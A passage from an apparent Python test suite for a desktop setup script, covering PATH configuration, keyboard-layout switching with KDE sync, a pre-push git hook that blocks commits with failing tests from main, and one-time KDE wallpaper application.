                self.skipTest("this systemd's generator does not read the test HOME (Ubuntu CI)")
            path = env["PATH"].split(":")
            self.assertIn(f"{home}/.local/bin", path)   # other environment.d files (Ubuntu: /snap/bin) may come first
            self.assertIn("/usr/bin", path)


class KeyboardLayoutTests(FixtureCase):
    """Per-machine layout (2026-12-18, user: Plancia is Italian)."""
    def run_layout(self, current, want, kde=False):
        self.mock("localectl", f'[[ $1 == status ]] && printf "{current}"; exit 0')
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"')
        feats = "kde" if kde else ""
        self.env["XDG_CONFIG_HOME"] = str(self.home / ".config")   # CI runners set their own
        return self.shell(f'SYSUP_KEYBOARD="{want}" SYSUP_FEATURES="{feats}"; _keyboard_layout; print_recap')

    def calls(self):
        p = Path(self.env["CALLS"])
        return p.read_text() if p.exists() else ""

    def test_italian_machine_gets_it_and_kde_follows(self):
        r = self.run_layout("    X11 Layout: us\\n   X11 Variant: intl\\n", "it", kde=True)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(self.calls(), "sudo localectl set-x11-keymap it pc105\n")
        kx = (self.home / ".config/kxkbrc").read_text()
        self.assertIn("[Layout]\nLayoutList=it\nVariantList=\nUse=true", kx)

    def test_already_set_changes_nothing(self):
        self.run_layout("    X11 Layout: us\\n   X11 Variant: intl\\n", "us intl")
        self.assertEqual(self.calls(), "")
        self.assertFalse((self.home / ".config/kxkbrc").exists())


class PrePushTests(unittest.TestCase):
    HOOK = Path(__file__).resolve().parents[1] / ".githooks/pre-push"

    def test_only_a_commit_whose_tests_pass_reaches_main(self):
        with tempfile.TemporaryDirectory() as d:
            env = {k: v for k, v in os.environ.items() if not k.startswith("GIT_")}
            git = lambda *a: subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@t", *a], cwd=d, env=env,
                                            check=True, capture_output=True, text=True).stdout.strip()
            git("init", "-q")
            test = Path(d) / "tests/test_a.py"
            test.parent.mkdir()
            shas = []
            for ok in ("True", "False"):
                test.write_text("import unittest\nclass Base(unittest.TestCase): pass\n"
                                f"class T(Base):\n    def test_x(self): self.assertTrue({ok})\n")
                git("add", "."); git("commit", "-qm", ok); shas.append(git("rev-parse", "HEAD"))
            def push(sha, ref="refs/heads/main"):
                return subprocess.run([self.HOOK], cwd=d, env={**env, "GIT_DIR": f"{d}/.git"}, text=True, capture_output=True,
                                      input=f"refs/heads/x {sha} {ref} {'0' * 40}\n")
            r = push(shas[0])                                      # the pushed commit counts, not the broken working tree
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertIn("tests passed", r.stderr)
            r = push(shas[1])
            self.assertEqual(r.returncode, 1)
            self.assertIn("test_x", r.stderr)
            self.assertEqual(push(shas[1], "refs/heads/other").returncode, 0)
            self.assertEqual(push("0" * 40).returncode, 0)         # deleting a branch


class KdeWallpaperTests(FixtureCase):
    """[kde] wallpaper, set inside Plasma once per value (2026-12-18, user: Plancia)."""
    def run_wp(self, desktop="KDE"):
        wp = self.home / ".local/share/wallpapers"
        wp.mkdir(parents=True, exist_ok=True)
        (wp / "bloom.svg").write_text("<svg/>")
        self.mock("plasma-apply-wallpaperimage", 'printf "%s\\n" "apply $*" >> "$CALLS"')
        return self.shell(f'XDG_CURRENT_DESKTOP={desktop} SYSUP_KDE_WALLPAPER=bloom.svg; _kde_wallpaper; _kde_wallpaper')

    def test_applied_once_in_plasma_only(self):
        self.run_wp(desktop="niri")
        self.assertFalse(Path(self.env["CALLS"]).exists())
        r = self.run_wp()
        self.assertEqual(Path(self.env["CALLS"]).read_text().count("apply "), 1, r.stdout + r.stderr)
        self.assertIn("wallpapers/bloom.svg", Path(self.env["CALLS"]).read_text())
